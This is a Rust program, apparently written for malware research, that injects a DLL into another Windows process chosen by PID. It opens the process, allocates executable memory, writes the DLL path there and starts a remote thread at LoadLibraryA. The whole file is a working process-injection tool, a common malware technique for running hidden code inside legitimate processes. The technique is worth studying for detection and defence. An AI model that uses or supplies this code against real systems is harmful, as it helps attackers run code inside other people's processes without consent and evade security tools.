use std::{env, num::ParseIntError, os::raw::c_void};

use windows::Win32::System::{
    Diagnostics::Debug::WriteProcessMemory,
    LibraryLoader::{GetModuleHandleA, GetProcAddress},
    Memory::{MEM_COMMIT, MEM_RESERVE, PAGE_EXECUTE_READWRITE, VirtualAllocEx},
    Threading::{CreateRemoteThread, OpenProcess, PROCESS_VM_OPERATION, PROCESS_VM_WRITE},
};
use windows::core::s;

fn main() {
    // get PID of target process
    let pid = collect_proc_addr().unwrap();

    // get handle target process
    let h_process = unsafe { OpenProcess(PROCESS_VM_OPERATION | PROCESS_VM_WRITE, false, pid) };
    let h_process = match h_process {
        Ok(h) => {
            println!("[+] Got handle to process ID {pid}, handle {:?}", h);
            h
        }
        Err(e) => panic!("[-] Could not get handle to process ID {pid}, error {e}"),
    };

    // get handle to Kernel32.dll in our current process -> this uses our current process, as Kernel32.dll is mapped to the same address for all processes
    let h_kernel32 = unsafe { GetModuleHandleA(s!("Kernel32.dll")) };
    let h_kernel32 = match h_kernel32 {
        Ok(h) => {
            println!("[+] Handle to Kernel32.dll: {:?}", h);
            h
        }
        Err(e) => panic!("[-] Could not get handle Kernel32.dll, error {e}"),
    };

    // get address of LoadLibraryA function in Kernel32.dll
    let load_library_fn_address = unsafe { GetProcAddress(h_kernel32, s!("LoadLibraryA")) };
    let load_library_fn_address = match load_library_fn_address {
        None => panic!("[-] Could not resolve the address of LoadLibraryA"),
        Some(addr) => {
            let addr = addr as *const ();
            println!("[+] Address of LoadLibraryA: {:p}", addr);
            addr
        }
    };

    let path_to_dll = "D:\\Ethical Hacking\\my-rust-tools\\MalwareResearch\\WindowsRs\\rust_dll\\target\\debug\\rust_dll.dll";
    // allocate buffer with the size of path_to_dll on remote process to acomodate for injection
    let remote_buffer_base_address = unsafe {
        VirtualAllocEx(
            h_process,
            None,
            size_of_val(path_to_dll),
            MEM_COMMIT | MEM_RESERVE,
            PAGE_EXECUTE_READWRITE,
        )
    };

    if remote_buffer_base_address.is_null() {
        panic!("[-] Failed allocating memory into remote process for DLL path");
    }

    println!(
        "[+] Remote buffer base address: {:p}",
        remote_buffer_base_address
    );

    // write path_to_dll to remote process memory
    let mut bytes_written: usize = 0;
    let buff_result = unsafe {
        WriteProcessMemory(
            h_process,
            remote_buffer_base_address,
            path_to_dll.as_ptr() as *const c_void,
            size_of_val(path_to_dll),
            Some(&mut bytes_written as *mut usize),
        )
    };

    match buff_result {
        Ok(_) => println!("[+] Bytes written to remote process: {:?}", bytes_written),
        Err(e) => println!("[-] Error writing to remote process, error: {e}"),
    }

    // convert the pointer of load_library_fn_address into function pointer
    let load_library_fn_address: Option<unsafe extern "system" fn(*mut c_void) -> u32> =
        Some(unsafe { std::mem::transmute(load_library_fn_address) });

    let mut thread: u32 = 0;

    let h_thread = unsafe {
        CreateRemoteThread(
            h_process,
            None,                             // default security descriptor
            0,                                // default stack size
            load_library_fn_address,          // pointer to the function to run
            Some(remote_buffer_base_address), // parameter to be passed to the function (in this case path_to_dll)
            0,                                // run immediately after thread creation
            Some(&mut thread as *mut u32),
        )
    };

    match h_thread {
        Ok(h) => println!("[+] Thread started, handle {:?}", h),
        Err(e) => println!("[-] Error occured creating thread {e}"),
    }
}

fn collect_proc_addr() -> Result<u32, ParseIntError> {
    let args: Vec<String> = env::args().collect();

    if args.len() < 2 {
        println!("[-] PID required");
    }

    let pid = args[1].clone();
    pid.parse::<u32>()
}
